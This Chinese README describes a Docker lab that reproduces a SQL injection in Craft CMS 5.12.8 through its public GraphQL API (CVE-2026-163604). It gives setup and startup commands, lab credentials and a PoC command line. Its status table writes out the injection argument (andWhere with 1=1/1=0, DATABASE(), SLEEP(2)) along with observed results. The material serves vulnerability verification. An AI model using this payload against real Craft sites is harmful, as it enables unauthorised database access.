# Craft CMS 5.12.8 漏洞复现环境（CVE-2026-163604）

单容器复现环境：Debian 12 + PHP 8.2 内置 HTTP 服务器 + MariaDB 10.11（`mariadb-server-core`）+ Craft CMS
**5.12.8**（composer 精确版本，`--no-dev`）。

- 漏洞：**CVE-2026-163604**（CWE-89，CVSS 9.8）——Craft CMS 5.12.8 的 GraphQL 关系参数
  `relatedToEntries` 未校验时被原样交给 `RelationArgumentHandler::getIds()`，随后
  `Entry::prepareQuery()` 对每个 criteria key 调用查询方法，令 `andWhere()` 收到原始 SQL。
- 复现结论：**PASS**（详见 `REPORT-CVE-2026-163604.md`、`poc/cve-2026-163604.py`、
  `evidence/CVE-2026-163604.pcap`）。

## 交付物与导入

- 镜像 tar 在**交付目录之外**的外部 tar 目录（本次交付位于 base 目录下的 `docker_tar/`）；
  校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准，交付目录内不含任何 `*.tar`。
- 导入与自发现镜像名：

```bash
docker load -i <外部 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep '^craftcms:5\.12\.8$' | head -1)
docker image inspect "$IMG" --format '{{.Id}}'   # 应为 MANIFEST.json 的 image.digest
```

- 镜像 digest：`sha256:edf6d4f0cd381fe2c613b9204cafce61fe1d1ea2d6fb558405a84be7fe9f44c7`（tag `craftcms:5.12.8`）。
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：profile `repro-rebuild`，
  before 559,923,553 字节 → after 403,716,581 字节；方法：多阶段构建（composer 依赖在 builder 阶段安装，
  运行层只留 php8.2 + `mariadb-server-core`）、`--no-install-recommends` 同层清理、去掉 `php8.2-gd` 与
  `mariadb-client` 构建期依赖、删除本层可删的 perl/文档/冗余 MariaDB 工具、缩小 InnoDB redo log
  （`innodb_log_file_size=8M`，96MB→8MB）。

## 启动

```bash
docker rm -f craft-repro 2>/dev/null
docker run -d --name craft-repro -p 127.0.0.1::8080 "$IMG"
sleep 5
docker port craft-repro 8080/tcp      # 查看宿主端口（每次重建随机分配，必须现查）
```

- 容器入口：先后台启动 `mariadbd`（数据目录 `/var/lib/mysql` 已烘焙进镜像，仅监听 `127.0.0.1:3306`），
  就绪后 `exec php -S 0.0.0.0:8080 -t /app/web /app/web/index.php`；启动约 4–6 秒。
- **安全提示**：请始终用 `-p 127.0.0.1::8080` 只绑定宿主回环；若改用 `-P`（大写），Docker 会把端口发布到宿主
  **所有接口**，本环境含弱默认凭据（见下），严禁暴露到公网或不可信网络。
- 就绪判断：`curl -sS --noproxy '*' http://127.0.0.1:<宿主端口>/` 返回 HTTP 200（Craft 站点首页）。
- 宿主机映射端口必须带 `--noproxy '*'`（或像 PoC 那样禁用代理）。

## 镜像内置状态（实验室值）

- `.env`：`CRAFT_ENVIRONMENT=production`、`CRAFT_DEV_MODE=false`（**复现关键**：devMode 关闭时 Craft
  移除 GraphQL `FieldsOnCorrectType` 校验规则）、`CRAFT_ALLOW_ADMIN_CHANGES=true`、DB 指向 `127.0.0.1` 的 `craft` 库。
- 站点：单站点（primary），`PRIMARY_SITE_URL=http://localhost:8080`。
- section `articles`（channel，无 URL）；entry type `article`（标题字段 + Entries 关系字段 `relatedEntries`）。
- 条目：`Article`（id 2）与 `Secret`（id 3），`Article.relatedEntries = [Secret]`。
- GraphQL：公开 schema `Public Schema`，scope `sections.<articles uid>:read` + `sites.<site uid>:read`，
  `isPublic=true`，公开 token（`__PUBLIC__`）已启用 → 匿名请求
  `POST /actions/graphql/api` + `Authorization: Bearer __PUBLIC__` 可用。
- 通用配置 `enableGraphqlCaching=false`（避免缓存干扰判定）。
- 实验室凭据（仅本镜像）：DB 用户 `craft` / 口令 `craftlabpw`；CP 管理员 `admin` / `CraftLab#2027`。
  **CVE 复现/PoC 不需要这两组凭据**（公开 schema + 固定公开 token 即可）。

## 复现方式

```bash
PORT=$(docker port craft-repro 8080/tcp | sed 's/.*://')
cd <交付目录>
python3 poc/cve-2026-163604.py --target "http://127.0.0.1:$PORT"
# 末行: REPRO_VERDICT: PASS ...

# 或验证器一体化（自动抓包 + nonce 绑定 + 校验）：
bash "$VUL_KIT/scripts/repro-verify.sh" poc/cve-2026-163604.py --project . \
    --cve CVE-2026-163604 --target "http://127.0.0.1:$PORT" --capture-port "$PORT"
# 末行: REPRO_VERIFY: PASS
```

PoC 会依次验证：基线查询、具体类型上参数被 GraphQL 校验拒绝（对照）、接口类型上
`andWhere: "1=0"` / `"1=1"` 的布尔盲注、`DATABASE()` 函数盲注、`SLEEP(2)` 时间盲注、非法 SQL 报错。
PoC 每个请求都带 `X-Repro-Nonce`（`REPRO_NONCE` 环境变量），用于 PCAP 证据绑定。

## 清理

```bash
docker rm -f craft-repro
```

数据目录已烘焙在镜像里，容器内对 DB 的改动不会保留；不挂载宿主卷。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163604 | PASS | 81 | evidence/CVE-2026-163604.pcap | poc/cve-2026-163604.py | REPORT-CVE-2026-163604.md | unauthenticated POST /actions/graphql/api (Authorization: Bearer __PUBLIC__, public schema) entries{relatedEntries(relatedToEntries:{a:{andWhere:"1=0"}})} -> relatedEntries=[] vs control [3]; andWhere "1=1" -> ['3']; DATABASE()='craft' -> ['3'] / false -> []; SLEEP(2) subquery -> 2.05s (baseline 0.19s); same arg inside ... on article_Entry rejected by GraphQL validation (andWhere not defined by EntryRelationCriteriaInput) |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
